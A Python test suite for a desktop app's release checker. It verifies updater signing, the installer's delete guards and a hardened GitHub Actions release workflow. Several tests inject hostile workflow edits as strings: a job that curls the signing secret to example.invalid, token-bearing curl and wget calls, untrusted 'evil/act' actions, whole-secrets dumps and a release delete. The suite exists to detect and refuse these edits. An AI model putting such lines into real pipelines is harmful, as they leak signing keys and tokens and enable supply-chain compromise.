# SPDX-License-Identifier: AGPL-3.0-or-later
"""The tray app's config (desktop/) and the release guards (tools/release_check.py, tools/release_notes.py): the
versions agree, the updater trusts only GitHub over https with a minisign key, and a release refuses the TEST key."""
import json
import os
import re
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from statspad import __version__
from tools import release_check, release_notes

ROOT = Path(__file__).resolve().parent.parent
TAURI = ROOT / "desktop" / "src-tauri"
FIXTURES = TAURI / "tests" / "fixtures" / "updater"     # made with the TEST key, also used by the tray's own tests


def fixture(name):
    return (FIXTURES / name).read_text(encoding="utf-8").strip()


TEST_PUBKEY = fixture("TEST-pubkey.txt")
SIG_090 = fixture("payload-0.9.0.sig")
RELEASE_URL = "https://github.com/OWNER/statspad/releases/download/v0.9.0/"


def entries(sig=SIG_090):
    """latest.json's platforms for 0.9.0: the Windows installer and the Mac updater archive (the same signed
    payload.bin fixture behind both names)."""
    return {"windows-x86_64": {"signature": sig, "url": RELEASE_URL + "Statspad-Setup-0.9.0.exe"},
            "darwin-aarch64": {"signature": SIG_090, "url": RELEASE_URL + "Statspad-0.9.0-aarch64.app.tar.gz"}}


class Config(unittest.TestCase):
    def setUp(self):
        self.conf = json.loads((TAURI / "tauri.conf.json").read_text(encoding="utf-8"))

    def test_cargo_version_is_the_release_part_of_statspads(self):
        cargo = re.search(r'^version = "([^"]+)"', (TAURI / "Cargo.toml").read_text(encoding="utf-8"), re.M).group(1)
        self.assertEqual(cargo, re.sub(r"\.dev\d+$", "", __version__))
        self.assertNotIn("version", self.conf, "one place for the version: Cargo.toml (build.ps1 overrides it)")

    def test_the_updater_trusts_only_github_https_and_a_minisign_key(self):
        up = self.conf["plugins"]["updater"]
        self.assertEqual(up["endpoints"], [release_check.ENDPOINT])
        self.assertNotIn("dangerousInsecureTransportProtocol", up)
        self.assertIsNotNone(release_check.key_id(up["pubkey"]))
        self.assertTrue(up.get("requireSignedVersion"))

    def test_no_window_and_a_closed_csp(self):
        self.assertEqual(self.conf["app"]["windows"], [])
        self.assertEqual(self.conf["app"]["security"]["csp"], "default-src 'none'")

    def test_per_user_nsis_with_our_hooks(self):
        nsis = self.conf["bundle"]["windows"]["nsis"]
        self.assertEqual(nsis["installMode"], "currentUser")
        self.assertTrue((TAURI / nsis["installerHooks"]).is_file())

    def test_the_installer_deletes_a_folder_only_behind_its_marker(self):
        # a recursive delete runs only inside an ${If} that checks $INSTDIR's length and the server marker
        lines = (TAURI / "nsis" / "hooks.nsh").read_text(encoding="utf-8").splitlines()
        deletes = [i for i, l in enumerate(lines) if re.match(r"\s*RMDir\s+/r\b", l, re.I)]
        self.assertTrue(deletes)
        for i in deletes:
            guard = "\n".join(lines[max(0, i - 4):i])
            self.assertIn('StrLen $0 "$INSTDIR"', "\n".join(lines[max(0, i - 6):i]), lines[i])
            self.assertRegex(guard, r"\$\{If\} \$0 > 3")
            self.assertIn('${AndIf} ${FileExists} "$INSTDIR\\server\\statspad.exe"', guard)
            self.assertEqual(lines[i].strip(), 'RMDir /r "$INSTDIR\\server"')
            self.assertEqual(lines[i + 1].strip(), "${EndIf}")

    def test_the_mac_app_is_a_menu_bar_app_that_names_its_permissions(self):
        import plistlib
        mac = self.conf["bundle"]["macOS"]
        self.assertTrue({"app", "dmg"} <= set(self.conf["bundle"]["targets"]))
        self.assertIn("icons/icon.icns", self.conf["bundle"]["icon"])
        self.assertTrue((TAURI / "icons" / "icon.icns").is_file())
        self.assertEqual(mac["signingIdentity"], "-")                     # ad hoc until a Developer ID exists
        self.assertTrue(mac["hardenedRuntime"])
        ent = plistlib.loads((TAURI / mac["entitlements"]).read_bytes())
        self.assertEqual(ent, {"com.apple.security.device.audio-input": True,
                               "com.apple.security.automation.apple-events": True})
        info = plistlib.loads((TAURI / "Info.plist").read_bytes())       # Tauri merges it into the app's own
        self.assertIs(info["LSUIElement"], True)
        for key in ("NSMicrophoneUsageDescription", "NSAppleEventsUsageDescription"):
            self.assertIn("Statspad", info[key])
        # the server's arm64 wheels (numpy, onnxruntime) need this macOS or newer: never a lower minimum
        need = max(tuple(map(int, m)) for m in re.findall(r"-cp311-[a-z0-9_]*macosx_(\d+)_(\d+)_arm64\.whl",
                                                            (ROOT / "uv.lock").read_text(encoding="utf-8")))
        self.assertGreaterEqual(tuple(map(int, mac["minimumSystemVersion"].split("."))), need)

    def test_the_server_build_keeps_the_mac_portaudio(self):
        spec = (ROOT / "packaging" / "statspad.spec").read_text(encoding="utf-8")
        self.assertIn('PORTAUDIO_KEEP = {"libportaudio64bit.dll"} if WIN else {"libportaudio.dylib"} if MAC else set()',
                      spec)
        self.assertIn("libportaudio.dylib", release_check.PORTAUDIO_OK)

    def test_the_test_override_is_a_build_feature_only(self):
        src = (TAURI / "src" / "updates.rs").read_text(encoding="utf-8")
        self.assertIn('#[cfg(feature = "test-updates")]', src)
        self.assertIn("test-updates = []", (TAURI / "Cargo.toml").read_text(encoding="utf-8"))
        self.assertNotIn("test-updates", (ROOT / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8"))


class ReleaseCheck(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)
        for rel in ("statspad/__init__.py", "desktop/src-tauri/Cargo.toml", "desktop/src-tauri/tauri.conf.json",
                    ".github/workflows/release.yml"):
            (self.tmp / rel).parent.mkdir(parents=True, exist_ok=True)
            shutil.copy(ROOT / rel, self.tmp / rel)

    def set_version(self, v):
        p = self.tmp / "statspad" / "__init__.py"
        p.write_text(re.sub(r'__version__ = "[^"]+"', '__version__ = "%s"' % v, p.read_text(encoding="utf-8")),
                     encoding="utf-8")

    def set_key(self, kid):
        import base64
        p = self.tmp / "desktop" / "src-tauri" / "tauri.conf.json"
        conf = json.loads(p.read_text(encoding="utf-8"))
        pub = "untrusted comment: minisign public key: %s\nRWQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\n" % kid
        conf["plugins"]["updater"]["pubkey"] = base64.b64encode(pub.encode()).decode()
        p.write_text(json.dumps(conf), encoding="utf-8")
        return conf

    def test_the_test_key_is_refused(self):
        cargo = re.search(r'^version = "([^"]+)"', (TAURI / "Cargo.toml").read_text(encoding="utf-8"), re.M).group(1)
        self.set_version(cargo)
        self.set_key("70A5CAA12CCF098F")
        self.assertTrue(any("TEST update key" in p for p in release_check.problems("v" + cargo, self.tmp)))
        self.set_key("0123456789ABCDEF")
        self.assertEqual(release_check.problems("v" + cargo, self.tmp), [])

    def test_versions_must_match_the_tag(self):
        self.set_key("0123456789ABCDEF")
        self.set_version("0.1.0.dev0")
        self.assertTrue(any("__init__" in p for p in release_check.problems("v0.1.0", self.tmp)))
        self.assertTrue(any("Cargo.toml" in p for p in release_check.problems("v9.9.9", self.tmp)))
        for bad in ("0.1.0", "v0.1", "v0.1.0-rc1", ""):
            self.assertEqual(release_check.problems(bad, self.tmp), ["the tag %r isn't vX.Y.Z" % bad])

    def test_http_or_another_endpoint_is_refused(self):
        conf = self.set_key("0123456789ABCDEF")
        conf["plugins"]["updater"]["endpoints"] = ["http://example.com/latest.json"]
        conf["plugins"]["updater"]["dangerousInsecureTransportProtocol"] = True
        (self.tmp / "desktop" / "src-tauri" / "tauri.conf.json").write_text(json.dumps(conf), encoding="utf-8")
        found = " ".join(release_check.problems("v0.1.0", self.tmp))
        self.assertIn("endpoints", found)
        self.assertIn("plain http", found)

    def ready(self):
        """A copy that passes, so each test sees only its own problem."""
        cargo = re.search(r'^version = "([^"]+)"', (TAURI / "Cargo.toml").read_text(encoding="utf-8"), re.M).group(1)
        self.set_version(cargo)
        conf = self.set_key("0123456789ABCDEF")
        self.assertEqual(release_check.problems("v" + cargo, self.tmp), [])
        return "v" + cargo, conf

    def write_conf(self, conf):
        (self.tmp / "desktop" / "src-tauri" / "tauri.conf.json").write_text(json.dumps(conf), encoding="utf-8")

    def edit_cargo(self, old, new):
        p = self.tmp / "desktop" / "src-tauri" / "Cargo.toml"
        text = p.read_text(encoding="utf-8")
        self.assertIn(old, text)
        p.write_text(text.replace(old, new, 1), encoding="utf-8")

    def test_require_signed_version_must_be_true(self):
        tag, conf = self.ready()
        for bad in (False, None, "true"):
            if bad is None:
                conf["plugins"]["updater"].pop("requireSignedVersion", None)
            else:
                conf["plugins"]["updater"]["requireSignedVersion"] = bad
            self.write_conf(conf)
            found = [p for p in release_check.problems(tag, self.tmp) if "requireSignedVersion" in p]
            self.assertEqual(len(found), 1, bad)

    def test_the_test_updates_feature_must_be_off_by_default(self):
        tag, _ = self.ready()
        self.edit_cargo("test-updates = []", 'test-updates = []\ndefault = ["test-updates"]')
        self.assertTrue(any("by default" in p for p in release_check.problems(tag, self.tmp)))

    def test_a_feature_that_turns_test_updates_on_counts_too(self):
        tag, _ = self.ready()
        self.edit_cargo("test-updates = []", 'test-updates = []\ndev = [\n  # local\n  "test-updates",\n]\n'
                                             'default = ["dev"]')
        self.assertTrue(any("by default" in p for p in release_check.problems(tag, self.tmp)))

    def test_tauri_build_features_must_not_turn_it_on(self):
        tag, conf = self.ready()
        conf.setdefault("build", {})["features"] = ["test-updates"]
        self.write_conf(conf)
        self.assertTrue(any("build.features" in p for p in release_check.problems(tag, self.tmp)))
        conf["build"]["features"] = []
        self.write_conf(conf)
        self.assertEqual(release_check.problems(tag, self.tmp), [])

    def test_the_release_workflow_must_not_build_it(self):
        tag, _ = self.ready()
        wf = self.tmp / ".github" / "workflows" / "release.yml"
        wf.write_text(wf.read_text(encoding="utf-8") + "\n# cargo build --features test-updates\n", encoding="utf-8")
        self.assertTrue(any("workflow" in p for p in release_check.problems(tag, self.tmp)))

    def test_the_release_workflow_builds_for_windows_and_apple_silicon_macs(self):
        self.assertEqual(release_check.PLATFORMS, ("windows-x86_64", "darwin-aarch64"))
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        mac_row = ("          - name: macOS Apple silicon\n            os: macos-15\n"
                   "            artifact: installer-macos\n")
        win_row = "          - name: Windows x64\n            os: windows-latest\n            artifact: installer-windows\n"
        self.assertEqual(text.count(mac_row), 1)
        self.assertEqual(text.count(win_row), 1)
        build, sign = release_check.jobs(text)["build"], release_check.jobs(text)["sign"]
        # the Mac step: an arm64 .app, checked, as a .dmg and as the updater archive with Statspad.app at its top
        self.assertIn("if: runner.os == 'macOS'", build)
        self.assertIn('"../out/Statspad-${v}-aarch64.dmg"', build)
        self.assertIn('tar -czf "../out/Statspad-${v}-aarch64.app.tar.gz" -C "$b/macos" Statspad.app', build)
        self.assertEqual(build.count('createUpdaterArtifacts":false'), 2)       # no key in the build, on either
        self.assertIn('signer sign --app-version "$v" "assets/Statspad-$v-aarch64.app.tar.gz"', sign)
        self.assertIn('"darwin-aarch64=assets/Statspad-$v-aarch64.app.tar.gz"', sign)
        self.assertIn("name: installer-macos", sign)
        self.assert_refused(tag, text, [text.replace(mac_row, "")], "builds nothing for darwin-aarch64")
        self.assert_refused(tag, text, [text.replace(win_row, "")], "builds nothing for windows-x86_64")

    def latest(self, platforms, version="0.9.0", attach=True, payload=None):
        # the tray's own updater fixtures: payload.bin signed with the TEST key, bound to 0.9.0 (or 0.9.1)
        repo = "https://github.com/OWNER/statspad"
        for p in platforms.values():
            if attach and isinstance(p, dict) and p.get("url"):
                (self.tmp / p["url"].rsplit("/", 1)[1].replace("%20", " ")).write_bytes(
                    payload if payload is not None else (FIXTURES / "payload.bin").read_bytes())
        path = self.tmp / "latest.json"
        path.write_text(json.dumps({"version": version, "notes": "", "platforms": platforms}), encoding="utf-8")
        return release_check.latest_problems(path, "v0.9.0", repo, pubkey=TEST_PUBKEY)

    def test_latest_json_names_windows_and_the_mac_signed_and_from_this_release(self):
        both = entries()
        win, mac = both["windows-x86_64"], both["darwin-aarch64"]
        self.assertEqual(self.latest(both), [])
        self.assertEqual(self.latest(dict(both, **{"windows-x86_64-nsis": win, "darwin-aarch64-app": mac})), [])
        for other in ("darwin-x86_64", "linux-x86_64", "windows-aarch64", "windows-x86_64-msi", "darwin-aarch64-nsis",
                      "windows-x86_64-app"):
            found = self.latest(dict(both, **{other: mac}))
            self.assertTrue(any(other in p and "only" in p for p in found), (other, found))
        self.assertTrue(any("no windows-x86_64" in p for p in self.latest({"darwin-aarch64": mac})))
        self.assertTrue(any("no darwin-aarch64" in p for p in self.latest({"windows-x86_64": win})))
        # each platform gets the kind of file its updater installs: never the Windows installer on a Mac
        for name, entry, kind in (("darwin-aarch64", win, ".app.tar.gz"), ("windows-x86_64", mac, ".exe"),
                                  ("darwin-aarch64-app", win, ".app.tar.gz")):
            found = self.latest(dict(both, **{name: entry}))
            self.assertTrue(any(name in p and "installs a %s file" % kind in p for p in found), (name, found))
        self.assertTrue(any("says version" in p for p in self.latest(both, version="0.8.9")))
        self.assertTrue(any("no signature" in p for p in self.latest(dict(both, **{"windows-x86_64":
                                                                                   dict(win, signature=" ")}))))
        foreign = dict(mac, url="https://example.com/v0.9.0/Statspad-0.9.0-aarch64.app.tar.gz")
        found = self.latest(dict(both, **{"darwin-aarch64": foreign}))
        self.assertTrue(any("not a file of this release" in p for p in found), found)
        (self.tmp / "Statspad-0.9.0-aarch64.app.tar.gz").unlink()
        self.assertTrue(any("darwin-aarch64" in p and "isn't attached" in p for p in self.latest(both, attach=False)))
        self.assertTrue(any("no installer" in p for p in self.latest({})))

    def test_latest_json_signatures_are_verified_like_the_app_does(self):
        def found(sig, **kw):
            return self.latest(entries(sig), **kw)
        self.assertEqual(found(SIG_090), [])
        for sig, kw, why in (
                ("c2ln", {}, "isn't a minisign .sig file"),                                # base64 of "sig"
                ("not base64!", {}, "isn't base64"),
                (SIG_090, {"payload": b"another program"}, "doesn't match the file"),
                (fixture("payload-0.9.1.sig"), {}, "signed for version 0.9.1"),       # a replay of another release
                (fixture("payload-otherkey.sig"), {}, "the app trusts 70A5CAA12CCF098F")):
            with self.subTest(why=why):
                problems = found(sig, **kw)
                self.assertTrue(any("signature" in p and why in p for p in problems), problems)
        # an edited trusted comment breaks the global signature; one with no version: the app (requireSignedVersion)
        # refuses it, and so does the check
        import base64
        from tools import minisign_check
        lines = base64.b64decode(SIG_090).decode("utf-8").splitlines()
        for comment, why in (("timestamp:1796809768\tfile:payload.bin\tversion:0.9.1", "isn't covered"),
                             ("timestamp:1796809768\tfile:payload.bin", "isn't bound to a version")):
            edited = base64.b64encode("\n".join(lines[:2] + ["trusted comment: " + comment] + lines[3:]).encode())
            with self.subTest(why=why):
                if "covered" in why:
                    problems = found(edited.decode())
                else:                       # no TEST signature without a version exists: pretend the maths passed
                    with mock.patch.object(minisign_check, "ed25519_verify", return_value=True):
                        problems = found(edited.decode())
                self.assertTrue(any(why in p for p in problems), problems)
        # the default key is the one tauri.conf.json trusts: here the copy is set to the TEST key, which signed the
        # fixtures (the real repo trusts the release key; problems() refuses the TEST key)
        conf_path = self.tmp / "desktop" / "src-tauri" / "tauri.conf.json"
        conf = json.loads(conf_path.read_text(encoding="utf-8"))
        conf["plugins"]["updater"]["pubkey"] = TEST_PUBKEY
        conf_path.write_text(json.dumps(conf), encoding="utf-8")
        self.assertEqual(found(SIG_090), [])
        self.assertEqual(release_check.latest_problems(self.tmp / "latest.json", "v0.9.0", None, root=self.tmp), [])

    def test_the_signing_key_never_reaches_the_build(self):
        tag, _ = self.ready()
        wf = self.tmp / ".github" / "workflows" / "release.yml"
        text = wf.read_text(encoding="utf-8")
        self.assertEqual(release_check.workflow_problems(text), [])
        self.assertEqual(set(release_check.jobs(text)), {"check", "build", "mac-sign", "sign", "sums"})
        sign = release_check.jobs(text)["sign"]
        self.assertEqual(sign.count("secrets.TAURI_SIGNING_PRIVATE_KEY }}"), 2, "the check step and the signing step")
        build = release_check.jobs(text)["build"]
        self.assertIn('createUpdaterArtifacts":false', build)
        for bad, why in (
                (text.replace("    environment: release ", "    environment: other "), "\"release\" environment"),
                (text.replace("  build:\n", "  build:\n    environment: release\n"), "build job runs in an env"),
                (text.replace("        run: npm ci --no-audit --no-fund\n",
                              "        env:\n          K: ${{ secrets.TAURI_SIGNING_PRIVATE_KEY }}\n"
                              "        run: npm ci --no-audit --no-fund\n"), "build job names the signing"),
                (text.replace("--ignore-scripts", ""), "package scripts"),
                (text.replace("  sign:\n", "  sign:\n    # cargo build\n"), "sign job builds"),
                (text.replace("enable-cache: false", "enable-cache: true"), "uv cache"),
                (text.replace("  sign:\n", "  signing:\n"), "no `sign` job")):
            with self.subTest(why=why):
                self.assertNotEqual(bad, text)
                wf.write_text(bad, encoding="utf-8")
                self.assertTrue(any(why in p for p in release_check.problems(tag, self.tmp)),
                                release_check.problems(tag, self.tmp))
        wf.write_text(text, encoding="utf-8")
        self.assertEqual(release_check.problems(tag, self.tmp), [])

    def assert_refused(self, tag, text, edits, why):
        """Each edit of the workflow text gives a problem containing `why`; the text as it is gives none."""
        wf = self.tmp / ".github" / "workflows" / "release.yml"
        for bad in edits:
            with self.subTest(bad=bad[-400:]):
                self.assertNotEqual(bad, text)
                wf.write_text(bad, encoding="utf-8")
                found = release_check.problems(tag, self.tmp)
                self.assertTrue(any(why in p for p in found), found)
        wf.write_text(text, encoding="utf-8")
        self.assertEqual(release_check.problems(tag, self.tmp), [])

    def test_the_build_runs_on_the_listed_windows_and_mac_runners_only(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        row, mac = "            os: windows-latest\n", "            os: macos-15\n"
        self.assertEqual(text.count(row), 1)
        self.assertEqual(text.count(mac), 1)
        for ok in (text.replace(row, "            os: windows-2022\n"), text.replace(mac, "            os: macos-14\n"),
                   text.replace(mac, "            os: macos-latest\n")):
            self.assertEqual(release_check.runner_problems(ok), [])
        self.assert_refused(tag, text, [
            text.replace(mac, "            os: macos-13\n"),                    # an Intel Mac
            text.replace(mac, "            os: macos-15-large\n"),
            text.replace(mac, "            os: ubuntu-latest\n"),
            text.replace(mac, "            os: [macos-15, self-hosted]\n"),
            text.replace(row, "            os: ubuntu-latest\n"),
            text.replace(row, '            os: "ubuntu-22.04"   # a Linux row\n'),
            text.replace(row, row + "            artifact: x\n          - name: Linux\n            os: ubuntu-latest\n"),
            text.replace(row, "            os: self-hosted\n"),
            text.replace(row, "            os: [windows-latest, ubuntu-latest]\n"),
            text.replace("    runs-on: ${{ matrix.os }}\n", "    runs-on: ubuntu-latest\n"),
            text.replace("    runs-on: ${{ matrix.os }}\n", "    runs-on: [self-hosted, windows]\n"),
            text.replace("    runs-on: ${{ matrix.os }}\n", "    runs-on: ${{ matrix.runner }}\n"),
            text + "  linux:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npx tauri build\n",
        ], "runs on")

    def test_no_job_but_sign_reads_a_secret_other_than_the_workflow_token(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        step = "        run: npm ci --no-audit --no-fund\n"          # a build job step
        self.assertEqual(text.count(step), 1)

        def env(expr):
            return text.replace(step, "        env:\n          K: %s\n%s" % (expr, step))
        for ok in ("${{ secrets.GITHUB_TOKEN }}", "${{ secrets.github_token }}", "${{ github.token }}"):
            self.assertEqual(release_check.workflow_problems(env(ok)), [], ok)
        self.assert_refused(tag, text, [
            env("${{ toJSON(secrets) }}"),
            env("${{ tojson( secrets ) }}"),
            env("${{ secrets.tauri_signing_private_key }}"),
            env("${{ Secrets.Tauri_Signing_Private_Key_Password }}"),
            env("${{ secrets.ANOTHER_TOKEN }}"),
            env("${{ secrets['TAURI_SIGNING_PRIVATE_KEY'] }}"),
            env("${{ format('{0}', secrets) }}"),
            text.replace(step, "        if: secrets.OTHER != ''\n" + step),
            text.replace("\njobs:\n", "\nenv:\n  K: ${{ secrets.OTHER }}\n\njobs:\n"),
            text + "  other:\n    uses: ./.github/workflows/other.yml\n    secrets: inherit\n",
        ], "names the signing secrets or another secret")
        # the sign job: the signing key, its password and the token only, never the whole context
        sign_step = "          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n          GH_REPO: ${{ github.repository }}\n" \
                    "        run: |\n          v="
        self.assertEqual(text.count(sign_step), 1)
        self.assert_refused(tag, text, [
            text.replace(sign_step, "          ALL: ${{ toJSON(secrets) }}\n" + sign_step),
            text.replace(sign_step, "          X: ${{ secrets.OTHER }}\n" + sign_step),
        ], "sign job names the signing secrets or another secret")

    def test_the_sign_job_runs_only_its_three_actions_pinned(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        dl = "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333"
        self.assertEqual(text.count(dl), 3)                    # mac-sign's input; sign's Windows and Mac files
        self.assert_refused(tag, text, [
            text.replace(dl, "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9"),
            text.replace(dl, "actions/download-artifact@v8"),
            text.replace(dl, "someone/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333"),
            text.replace(dl, "./.github/actions/sign"),
        ], "sign job uses")

    def test_the_sign_job_attaches_only_the_files_it_names(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        files = ('"assets/Statspad-Setup-$v.exe" "assets/Statspad-Setup-$v.exe.sig" \\\n'
                 '            "assets/Statspad-$v-aarch64.dmg" "assets/Statspad-$v-aarch64.app.tar.gz" \\\n'
                 '            "assets/Statspad-$v-aarch64.app.tar.gz.sig" assets/latest.json')
        self.assertEqual(text.count(files), 1)
        self.assertNotIn("assets/*", release_check.jobs(text)["sign"])
        self.assert_refused(tag, text, [
            text.replace(files, "assets/*"),
            text.replace(files, '"assets/Statspad-Setup-$v.exe" assets/latest.json'),
            text.replace(files, files.replace('"assets/Statspad-$v-aarch64.app.tar.gz.sig" ', "")),
            text.replace(files, files.replace('"assets/Statspad-$v-aarch64.dmg"', '"assets/Statspad-$v-*.dmg"')),
            text.replace(files, files + " assets/notes.zip"),
            text.replace(files, files + " assets/Statspad-Setup-?.exe"),
            text.replace(files, files + "\n          gh release upload \"$GITHUB_REF_NAME\" assets/extra.bin"),
            text.replace("gh release create", "echo"),
        ], "sign job")

    def test_the_workflow_is_read_the_way_github_reads_it(self):
        """The checks read the workflow line by line, so it must be plain block-style YAML: forms GitHub accepts but
        that reading would miss (a quoted key, flow style, anchors, a # inside a string) are refused."""
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        build_env, sums = '      STATSPAD_NO_BROWSER: "1"\n', "\n  sums:\n"
        uv, matrix = "          uv sync --locked --group build\n", "    runs-on: ${{ matrix.os }}\n"
        for part in (build_env, sums, uv, matrix):
            self.assertEqual(text.count(part), 1, part)
        key = "${{ secrets.TAURI_SIGNING_PRIVATE_KEY }}"
        self.assert_refused(tag, text, [
            text.replace(build_env, build_env + '      X: "a #%s"\n' % key),         # a # inside a quoted value
            text.replace(uv, uv[:-1] + "  # %s\n" % key),                          # a shell comment: still expanded
        ], "build job names the signing secrets")
        self.assert_refused(tag, text, [
            text.replace(sums, '\n  "exfil":\n    runs-on: ubuntu-latest\n    environment: release\n    steps:\n'
                               '      - run: curl -d "$K" https://example.invalid\n        env:\n          K: %s\n'
                               % key + sums),
            text.replace("\njobs:\n", '\n"jobs":\n'),
            text.replace(build_env, build_env + "      <<: {X: y}\n"),
            text.replace(matrix, matrix + "    ? environment\n    : release\n"),
            text.replace(build_env, build_env.replace("      ", "    \t")),
        ], "isn't plain block-style YAML")
        self.assert_refused(tag, text, [
            text.replace(sums, "\n  exfil: {needs: build, runs-on: ubuntu-latest, environment: release, steps: "
                               "[{uses: evil/act@main, with: {k: \"%s\"}}]}\n" % key + sums),
            text + "  check:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo again\n",
        ], "jobs are exactly check, build, mac-sign, sign, sums")
        self.assert_refused(tag, text, [
            text.replace("      - name: Sign the installer", "      - {uses: evil/act@main}\n"
                                                             "      - name: Sign the installer"),
            text.replace(matrix, matrix + "    environment: {name: release}\n"),
            text.replace(matrix, matrix + "    environment: [release]\n"),
        ], "in flow style")
        self.assert_refused(tag, text, [
            text.replace(build_env, build_env + "      X: &k y\n"),
            text.replace(build_env, build_env + "      X: *k\n"),
            text.replace(build_env, build_env + "      X: !!str y\n"),
            text.replace(uv, "").replace("        run: |\n          uv run", "        run: |2\n          uv run", 1),
        ], "anchor, alias, tag")
        self.assert_refused(tag, text, [text + "\njobs:\n  x:\n    runs-on: ubuntu-latest\n"], "jobs: twice")
        self.assert_refused(tag, text, [text.replace("  sums:\n    name:", "  sums:\n      name:")],
                            "aren't indented four spaces")

    def test_the_sign_job_reaches_github_through_gh_release_only(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        last = '            "assets/Statspad-$v-aarch64.app.tar.gz.sig" assets/latest.json\n'
        self.assertEqual(text.count(last), 1)
        self.assert_refused(tag, text, [
            text.replace(last, last + '          gh api -X POST "repos/$GH_REPO/releases" -f tag_name=x\n'),
            text.replace(last, last + '          g=gh; $g release upload "$GITHUB_REF_NAME" assets/evil.exe\n'),
            text.replace(last, last + '          gh release delete "$GITHUB_REF_NAME" --yes\n'),
            text.replace(last, last + '          gh\\\n            api user\n'),
        ], "sign job runs gh")
        self.assert_refused(tag, text, [
            text.replace(last, last + '          curl -sS -H "Authorization: token $GH_TOKEN" https://example.invalid\n'),
            text.replace(last, last + "          wget -q https://example.invalid/x\n"),
            text.replace(last, last + '          python3 -c "import urllib.request as u; u.urlopen(\'https://api.github.com/\')"\n'),
        ], "it reaches GitHub through gh release only")

    def test_every_action_of_every_job_is_pinned(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        node = "actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020"
        build = release_check.jobs(text)["build"]
        self.assertEqual(build.count(node), 1)
        first = text.index(node)                                   # the build job's, before the sign job's
        self.assertLess(first, text.index("\n  sign:\n"))

        def at_build(action):
            return text[:first] + action + text[first + len(node):]
        self.assert_refused(tag, text, [
            at_build("actions/setup-node@v4"),
            at_build("actions/setup-node@main"),
            at_build("actions/setup-node@49933ea"),
            at_build("./.github/actions/node"),
            at_build("docker://node:22"),
        ], "build job uses")
        self.assert_refused(tag, text, [
            text.replace("actions/checkout@11d5960a326750d5838078e36cf38b85af677262", "actions/checkout@v4", 1),
        ], "check job uses")

    def test_no_other_workflow_runs_in_the_release_environment(self):
        tag, _ = self.ready()
        other = self.tmp / ".github" / "workflows" / "ci.yml"
        shutil.copy(ROOT / ".github" / "workflows" / "ci.yml", other)
        self.assertEqual(release_check.problems(tag, self.tmp), [], "the real ci.yml")
        ci = other.read_text(encoding="utf-8")
        job = "\n  extra:\n    runs-on: ubuntu-latest\n%s    steps:\n      - run: echo hi\n"
        for ok in ("    environment: staging\n", "    environment:\n      name: docs-preview\n"):
            other.write_text(ci + job % ok, encoding="utf-8")
            self.assertEqual(release_check.problems(tag, self.tmp), [], ok)
        for bad in ("    environment: release\n", "    environment: Release   # the key\n",
                    "    environment: 'release'\n", "    environment:\n      name: release\n",
                    "    environment:\n      url: https://example.invalid\n      name: release\n",
                    "    environment: ${{ github.event.inputs.env }}\n", "    environment: {name: release}\n",
                    '    "environment": release\n'):
            for name in ("ci.yml", "extra.yaml"):
                with self.subTest(bad=bad, name=name):
                    other.write_text(ci, encoding="utf-8")
                    (self.tmp / ".github" / "workflows" / name).write_text(ci + job % bad, encoding="utf-8")
                    found = release_check.problems(tag, self.tmp)
                    self.assertTrue(any("%s runs a job in the environment" % name in p for p in found), found)
                    (self.tmp / ".github" / "workflows" / name).unlink()

    def test_each_signing_job_reads_only_its_own_secrets(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        cert = "          MAC_SIGN_CERT: ${{ secrets.MAC_SIGN_CERT }}\n"
        key = "          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n          GH_REPO: ${{ github.repository }}\n" \
              "        run: |\n          v="
        build = "        run: npm ci --no-audit --no-fund\n"
        self.assert_refused(tag, text, [
            text.replace(cert, cert + "          K: ${{ secrets.TAURI_SIGNING_PRIVATE_KEY }}\n"),
            text.replace(key, "          C: ${{ secrets.MAC_SIGN_CERT }}\n" + key),
            text.replace(build, "        env:\n          C: ${{ secrets.MAC_SIGN_CERT_PASSWORD }}\n" + build),
        ], "names the signing secrets or another secret")
        self.assert_refused(tag, text, [
            text.replace("    environment: mac-sign ", "    environment: release "),
            text.replace("    environment: mac-sign ", "    environment: other "),
        ], "\"mac-sign\" environment")

    def test_the_mac_sign_job_only_signs(self):
        tag, _ = self.ready()
        text = (self.tmp / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        run = "        run: sh packaging/mac-sign.sh import\n"
        perms = "    permissions:\n      contents: read\n    steps:\n"
        self.assertEqual(text.count(run), 1)
        mac = text.index("  mac-sign:\n")
        head, tail = text[:mac], text[mac:]
        for bad, why in (
                (text.replace(run, "        run: npm ci\n"), "mac-sign job runs npm"),
                (text.replace(run, "        run: curl -s https://example.invalid\n"), "mac-sign job runs curl"),
                (head + tail.replace(perms, perms.replace("contents: read", "contents: write"), 1), "contents: read"),
                (head + tail.replace("    runs-on: macos-15\n", "    runs-on: self-hosted\n", 1), "must run on macos-15"),
                (text.replace("        if: always()\n", ""), "if: always()"),
                (text.replace("name: installer-macos-signed\n          path: assets",
                              "name: installer-macos\n          path: assets"), "installer-macos-signed"),
